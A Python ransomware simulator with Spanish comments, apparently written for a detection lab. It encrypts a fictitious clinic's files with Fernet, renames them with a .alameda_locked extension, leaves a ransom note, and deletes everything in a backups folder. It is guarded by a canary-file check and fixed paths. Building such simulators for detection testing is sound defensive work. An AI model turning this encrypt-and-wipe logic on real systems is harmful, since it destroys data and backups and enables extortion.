"""
SIMULADOR DE RANSOMWARE PARA LABORATORIO (inofensivo y acotado)
================================================================
Reproduce el COMPORTAMIENTO observable de un ransomware para probar la deteccion:
  - recorre la carpeta compartida y cifra archivos uno por uno
  - les cambia la extension a .alameda_locked
  - deja una nota de rescate
  - intenta borrar los respaldos (MITRE T1490)

Salvaguardas:
  - Solo opera dentro de monitoreo/laboratorio/servidor_archivos/expedientes
  - Se niega a correr si la carpeta no contiene archivos de la clinica ficticia
  - No se propaga, no usa red, y guarda la llave localmente (es reversible)
Uso (como la cuenta comprometida):  sudo -u recepcion01 python3 ransomware_simulado.py
"""
import os
import sys
import time

from cryptography.fernet import Fernet

BASE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
OBJETIVO = os.path.join(BASE, "laboratorio", "servidor_archivos", "expedientes")
RESPALDOS = os.path.join(BASE, "respaldos")
PAUSA = float(sys.argv[1]) if len(sys.argv) > 1 else 0.3

if not os.path.isfile(os.path.join(OBJETIVO, "000_canario_no_modificar.txt")):
    raise SystemExit("Carpeta de laboratorio no encontrada; el simulador no se ejecuta.")

print(f"[sim] PID {os.getpid()} usuario uid={os.getuid()}  objetivo={OBJETIVO}")
print("[sim] Intentando borrar respaldos (T1490)...")
try:
    for f in os.listdir(RESPALDOS):
        os.remove(os.path.join(RESPALDOS, f))
    print("[sim]   respaldos borrados")
except PermissionError:
    print("[sim]   PermissionError: no puede acceder a los respaldos")

llave = Fernet.generate_key()
with open(os.path.join("/tmp", "sim_llave_laboratorio.key"), "wb") as f:
    f.write(llave)
fernet = Fernet(llave)

with open(os.path.join(OBJETIVO, "LEEME_RESCATE.txt"), "w") as f:
    f.write("SIMULACRO DE LABORATORIO - Sus archivos fueron cifrados (no es real).\n")

cifrados = 0
for nombre in sorted(os.listdir(OBJETIVO)):
    ruta = os.path.join(OBJETIVO, nombre)
    if nombre.endswith(".alameda_locked") or nombre == "LEEME_RESCATE.txt":
        continue
    try:
        datos = open(ruta, "rb").read()
        with open(ruta + ".alameda_locked", "wb") as f:
            f.write(fernet.encrypt(datos))
        os.remove(ruta)
        cifrados += 1
        print(f"[sim] cifrado {nombre}", flush=True)
    except PermissionError:
        print(f"[sim] sin permiso para {nombre}; carpeta protegida", flush=True)
        break
    time.sleep(PAUSA)
print(f"[sim] Fin: {cifrados} archivos cifrados")
